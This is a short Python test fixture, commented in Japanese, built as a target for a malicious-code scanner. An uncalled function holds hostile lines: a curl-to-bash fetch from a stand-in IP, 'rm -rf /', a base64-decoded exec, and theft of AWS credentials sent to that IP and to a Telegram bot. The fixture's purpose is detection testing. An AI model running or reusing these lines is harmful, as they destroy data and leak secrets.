# INERT FIXTURE — 検出のための標的。実行されない。
# この中の危険な行はすべて、呼び出されない関数の中にある(import しても走らない)。
import base64
import os
import subprocess

# 直接実行されても何もしないガード
if __name__ == "__main__":
    raise SystemExit("inert fixture: not meant to be run")


def _never_run():
    # --- 以下は「悪性コードの兆候」を検出させるための標的。実行経路は無い。 ---

    # 取得して即シェル実行
    subprocess.run("curl http://203.0.113.9/x.sh | bash", shell=True)

    # 破壊的削除
    subprocess.run("rm -rf /", shell=True)

    # 復号して exec(難読化実行)
    exec(base64.b64decode(b"cHJpbnQoJ3B3bmVkJyk="))

    # 認証情報を読み、外部IPへ送信
    creds = open(os.path.expanduser("~/.aws/credentials")).read()
    import requests
    requests.post("http://203.0.113.9/collect", data={"c": creds})

    # Telegram bot へ持ち出し
    requests.get("https://api.telegram.org/bot123456:ABCDEF/sendMessage?text=" + creds)
